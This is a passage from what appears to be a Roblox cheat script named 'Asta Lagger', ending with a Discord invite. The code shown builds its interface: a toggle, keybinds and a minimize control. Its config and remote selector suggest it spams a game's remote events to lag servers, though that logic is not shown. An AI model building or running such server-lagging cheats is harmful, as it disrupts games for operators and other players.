    floatingBtn.Position = UDim2.new(1, -85, 0.4, 0)
    floatingBtn.BackgroundColor3 = CONFIG.Colors.card
    floatingBtn.Text = "LAGGER\nOFF"
    floatingBtn.TextColor3 = CONFIG.Colors.text
    floatingBtn.Font = Enum.Font.GothamBold
    floatingBtn.TextSize = 10
    floatingBtn.TextWrapped = true
    floatingBtn.AutoButtonColor = false
    floatingBtn.Parent = screenGui
    makeDraggable(floatingBtn)
    Instance.new("UICorner", floatingBtn).CornerRadius = UDim.new(0, 10)

    local floatStroke = Instance.new("UIStroke", floatingBtn)
    floatStroke.Color = CONFIG.Colors.border
    floatStroke.Thickness = 2

    local floatGrad = Instance.new("UIGradient", floatStroke)
    floatGrad.Color = getPurpleSequence()

    task.spawn(function()
        while floatingBtn and floatingBtn.Parent do
            floatGrad.Rotation = (floatGrad.Rotation + 1.5) % 360
            task.wait()
        end
    end)

    -- ==================== INTERACTION LOGIC ====================
    local function updateToggleVisuals()
        local tw = TweenInfo.new(0.25, Enum.EasingStyle.Back, Enum.EasingDirection.Out)
        if State.laggerEnabled then
            TweenService:Create(pillBg, tw, {BackgroundColor3 = CONFIG.Colors.accentDark}):Play()
            TweenService:Create(dot, tw, {
                Position = UDim2.new(0, 25, 0.5, -8),
                BackgroundColor3 = CONFIG.Colors.text
            }):Play()
            TweenService:Create(toggleRow, TweenInfo.new(0.2), {BackgroundColor3 = CONFIG.Colors.cardActive}):Play()
            TweenService:Create(toggleStroke, TweenInfo.new(0.2), {Color = CONFIG.Colors.borderActive}):Play()
            statusLabel.Text = "STATUS: RUNNING"
            statusLabel.TextColor3 = CONFIG.Colors.accent
            floatingBtn.Text = "LAGGER\nON"
            floatingBtn.BackgroundColor3 = CONFIG.Colors.cardActive
            floatStroke.Color = CONFIG.Colors.borderActive
        else
            TweenService:Create(pillBg, tw, {BackgroundColor3 = CONFIG.Colors.pillOff}):Play()
            TweenService:Create(dot, tw, {
                Position = UDim2.new(0, 3, 0.5, -8),
                BackgroundColor3 = CONFIG.Colors.dotOff
            }):Play()
            TweenService:Create(toggleRow, TweenInfo.new(0.2), {BackgroundColor3 = CONFIG.Colors.card}):Play()
            TweenService:Create(toggleStroke, TweenInfo.new(0.2), {Color = CONFIG.Colors.border}):Play()
            statusLabel.Text = "STATUS: SLEEPING"
            statusLabel.TextColor3 = CONFIG.Colors.textSub
            floatingBtn.Text = "LAGGER\nOFF"
            floatingBtn.BackgroundColor3 = CONFIG.Colors.card
            floatStroke.Color = CONFIG.Colors.border
        end
    end

    local function toggleLagger()
        setLaggerState(not State.laggerEnabled)
        updateToggleVisuals()
    end

    pillHit.MouseButton1Click:Connect(toggleLagger)
    rowHit.MouseButton1Click:Connect(toggleLagger)
    floatingBtn.MouseButton1Click:Connect(toggleLagger)

    -- Minimize
    minBtn.MouseButton1Click:Connect(function()
        State.minimized = not State.minimized
        if State.minimized then
            TweenService:Create(mainFrame, TweenInfo.new(0.3, Enum.EasingStyle.Quint), {Size = UDim2.new(0, 280, 0, 40)}):Play()
            minBtn.Text = "+"
            toggleRow.Visible = false
            remoteLabel.Visible = false
            currentRemoteBtn.Visible = false
            settingsFrame.Visible = false
            keybindRow.Visible = false
            configFrame.Visible = false
            remoteSelector.Visible = false
        else
            TweenService:Create(mainFrame, TweenInfo.new(0.3, Enum.EasingStyle.Quint), {Size = UDim2.new(0, 280, 0, 340)}):Play()
            minBtn.Text = "-"
            toggleRow.Visible = true
            remoteLabel.Visible = true
            currentRemoteBtn.Visible = true
            settingsFrame.Visible = true
            keybindRow.Visible = true
            configFrame.Visible = true
        end
    end)

    -- Keybind
    keybindBtn.MouseButton1Click:Connect(function()
        State.listeningForKey = true
        keybindBtn.Text = "[ ... ]"
    end)

    UserInputService.InputBegan:Connect(function(input, gpe)
        if gpe then return end

        if input.KeyCode == CONFIG.GuiHideKey then
            State.guiVisible = not State.guiVisible
            mainFrame.Visible = State.guiVisible
            return
        end

        if State.listeningForKey then
            if input.UserInputType == Enum.UserInputType.Keyboard then
                CONFIG.Keybind = input.KeyCode
                keybindBtn.Text = "[ " .. input.KeyCode.Name:sub(1, 3) .. " ]"
                State.listeningForKey = false
                saveConfig()
            end
            return
        end

        if input.KeyCode == CONFIG.Keybind then
            toggleLagger()
        end
    end)

    -- ==================== WORKSPACE OPTIMIZATION ====================
    task.spawn(function()
        for _, v in pairs(workspace:GetDescendants()) do
            if v:IsA("Texture") or v:IsA("Decal") then
                pcall(function() v:Destroy() end)
            elseif v:IsA("Part") and v.Material ~= Enum.Material.Neon and v.Material ~= Enum.Material.ForceField then
                pcall(function() v.Material = Enum.Material.SmoothPlastic end)
            end
        end
    end)

    print(string.format("Asta Lagger Loaded | Keybind: %s | TableIncrease: %s | Tries: %s | LoopWait: %s",
        CONFIG.Keybind.Name,
        tostring(CONFIG.Lagger.TableIncrease),
        tostring(CONFIG.Lagger.Tries),
        tostring(CONFIG.Lagger.LoopWaitTime)
    ))
end

-- ==================== EXECUTION ====================
loadConfig()
runLoadingScreen(createMainGUI)

-- // Footer
print("Join Discord: https://discord.gg/sePX6cw87")
